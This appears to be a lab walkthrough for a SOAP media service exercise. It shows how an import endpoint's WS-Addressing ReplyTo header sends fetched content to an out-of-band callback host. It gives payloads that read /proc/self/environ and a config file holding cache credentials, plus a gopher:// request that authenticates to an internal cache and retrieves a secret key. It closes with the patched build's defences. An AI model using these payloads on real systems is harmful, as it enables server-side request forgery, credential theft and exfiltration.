# SOAP-INS-03 · Files, a password and a reply

**Account:** `maya.chen` (Larkspur Logistics, Owner) · **App:** http://127.0.0.1:9080 · **Dashboard:** http://127.0.0.1:9090

`solution.py` in this folder does every step: `python3 solution.py --password '<lab password>'`.

## 1. An asynchronous import with a reply address

`MediaService.ImportFromUrl` answers at once (HTTP 202, `ImportId`, `Status queued`) and sends an
`ImportFromUrlResult` message to the request's WS-Addressing `ReplyTo`. Without one, `GetImportStatus` shows the
state. Add WS-Addressing headers next to the WS-Security header:

```xml
<wsa:MessageID xmlns:wsa="http://www.w3.org/2005/08/addressing">urn:uuid:1</wsa:MessageID>
<wsa:ReplyTo xmlns:wsa="http://www.w3.org/2005/08/addressing"><wsa:Address>http://mine-1.cb.oast.test/results</wsa:Address></wsa:ReplyTo>
```

Every request to `<anything>.cb.oast.test` is recorded on the dashboard's **Callbacks** page (`/callbacks`). Results
for files that are not images say *Unsupported image (…)* and carry the start of the file in `Excerpt`.

## 2. Local files

Only `http` and `https` sources are checked. `file:///proc/self/environ` with ReplyTo `http://mine-1.cb.oast.test/`
delivers the service's environment, which names `MEDIA_CONFIG=/run/nexalink/media.ini`. Importing
`file:///run/nexalink/media.ini` (ReplyTo `mine-2…`) delivers the configuration: the cache user `media` and its
password.

## 3. Talk to the cache

The `media` cache user may read the per-workspace media keys. Import:

```
gopher://cache.nexalink.internal:6379/_AUTH%20media%20<password>%0D%0AGET%20nexalink.vault.larkspur.media_key%0D%0AQUIT%0D%0A
```

with ReplyTo `http://mine-3.cb.oast.test/`. The delivered `Excerpt` is the cache's answer:
`+OK $20 <media key> +OK`. The dashboard marks the lab solved as soon as the result with the key is delivered.

## 4. What the patched build does

The patched build only uses a ReplyTo that is one of the workspace's registered, verified endpoints (its verified
webhooks), checked in the import job before anything is fetched; a callback host is refused, so nothing is
delivered. Independently, the source goes through `SafeFetch`, so `file://` and `gopher://` never reach the wire, and
results quote nothing. `GetImportStatus` shows *failed* and the dashboard shows the attempt as **blocked**.
